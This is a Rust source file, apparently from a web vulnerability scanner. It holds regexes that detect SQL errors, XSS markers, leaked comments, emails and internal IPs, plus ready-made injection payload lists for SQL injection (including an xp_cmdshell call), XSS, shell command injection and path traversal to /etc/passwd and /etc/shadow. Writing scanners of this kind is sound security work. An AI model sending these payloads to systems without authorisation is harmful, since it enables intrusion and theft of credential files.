use once_cell::sync::Lazy;
use regex::{Regex, RegexSet};

pub static SQL_ERROR_PATTERNS: Lazy<RegexSet> = Lazy::new(|| {
    RegexSet::new([
        r"(?i)you have an error in your sql syntax",
        r"(?i)warning.*mysql",
        r"(?i)unclosed quotation mark",
        r"(?i)sqlite.*error",
        r"(?i)sqlite3::",
        r"(?i)postgresql.*error",
        r"(?i)driver.*error.*\d+",
        r"(?i)ora-\d{5}",
        r"(?i)pl/sql.*error",
        r"(?i)odbc.*error",
        r"(?i)sqlcmd.*error",
        r"(?i)incorrect syntax near",
        r"(?i)syntax error at or near",
        r"(?i)division by zero",
        r"(?i)unknown column",
        r"(?i)unknown table",
        r"(?i)column.*does not exist",
        r"(?i)table.*does not exist",
        r"(?i)unexpected end of sql",
        r"(?i)mysql_fetch",
        r"(?i)mysql_num_rows",
        r"(?i)mysql_query",
        r"(?i)pg_query",
        r"(?i)sqlsrv",
        r"(?i)sqlite_",
        r"(?i)not a valid file",
    ])
    .unwrap()
});

pub static XSS_PATTERNS: Lazy<RegexSet> = Lazy::new(|| {
    RegexSet::new([
        r"(?i)<script[^>]*>.*</script>",
        r"(?i)on\w+\s*=\s*['\x22].*['\x22]",
        r"(?i)javascript\s*:",
        r"(?i)<img[^>]*onerror\s*=.*>",
        r"(?i)<[^>]*onload\s*=.*>",
        r"(?i)<svg[^>]*onload\s*=.*>",
        r"(?i)<body[^>]*onload\s*=.*>",
        r"(?i)alert\s*\(",
        r"(?i)prompt\s*\(",
        r"(?i)confirm\s*\(",
        r"(?i)document\.cookie",
        r"(?i)document\.write",
        r"(?i)eval\s*\(",
        r"(?i)fromcharcode",
        r"(?i)<style[^>]*>.*</style>",
    ])
    .unwrap()
});

pub static SENSITIVE_COMMENTS: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(?i)(?:TODO|FIXME|HACK|BUG|SECURITY|PASSWORD|API_KEY|SECRET|TOKEN).*-->").unwrap()
});

pub static EMAIL_PATTERN: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}").unwrap()
});

pub static INTERNAL_IP: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2[0-9]|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|127\.\d{1,3}\.\d{1,3}\.\d{1,3})\b").unwrap()
});

pub static DIRECTORY_PATTERNS: Lazy<RegexSet> = Lazy::new(|| {
    RegexSet::new([
        r"(?i)index\s+of\s+",
        r"(?i)<title>index\s+of",
        r"(?i)parent\s+directory</a>",
        r"(?i)directory\s+listing",
        r"(?i)folder\s+listing",
        r"\[to parent directory\]",
    ])
    .unwrap()
});

pub const SQLI_PAYLOADS: &[&str] = &[
    "'", "''", "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' #",
    "' OR '1'='1'/*", "\" OR \"1\"=\"1", "\" OR \"1\"=\"1\" --",
    "' OR 1=1 --", "' OR 1=1 #", "' OR 1=1/*",
    "' OR '1'='1' ORDER BY 1--", "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--", "' UNION SELECT NULL,NULL,NULL--",
    "admin' --", "admin' #", "admin'/*",
    "' AND 1=1 --", "' AND 1=2 --",
    "' AND SLEEP(3) --", "' OR SLEEP(3) --",
    "' AND 1=1 AND '1'='1", "' AND 1=2 AND '1'='1",
    "1' AND '1' = '1", "1' AND '1' = '2",
    "' OR '1'='1'", "'; SELECT 1; --",
    "'; EXEC xp_cmdshell('whoami'); --",
];

pub const XSS_PAYLOADS: &[&str] = &[
    "<script>alert(1)</script>", "<script>prompt(1)</script>",
    "\"><script>alert(1)</script>", "'><script>alert(1)</script>",
    "</script><script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>", "<body onload=alert(1)>",
    "javascript:alert(1)", "\" autofocus onfocus=alert(1) x=\"",
    "'-alert(1)-'", "<a href=\"javascript:alert(1)\">click</a>",
    "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>",
    "<select autofocus onfocus=alert(1)>", "<textarea autofocus onfocus=alert(1)>",
    "<keygen autofocus onfocus=alert(1)>",
];

pub const CMDI_PAYLOADS: &[&str] = &[
    "; id", "| id", "`id`", "$(id)", "; whoami", "| whoami",
    "`whoami`", "$(whoami)", "& ping -c 1 127.0.0.1 &",
    "| ping -n 1 127.0.0.1", "'; cat /etc/passwd; '",
    "\"& dir &\"", "| dir", "$(cat /etc/passwd)", "`cat /etc/passwd`",
];

pub const LFI_PAYLOADS: &[&str] = &[
    "../../../etc/passwd", "..%2f..%2f..%2fetc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
    "....//....//....//etc/passwd", "..\\/..\\/..\\/etc/passwd",
    "/etc/passwd", "file:///etc/passwd",
    "../../../../../../../../etc/passwd", "../../../etc/shadow",
    "../../../etc/hosts", "../../../etc/issue",
];
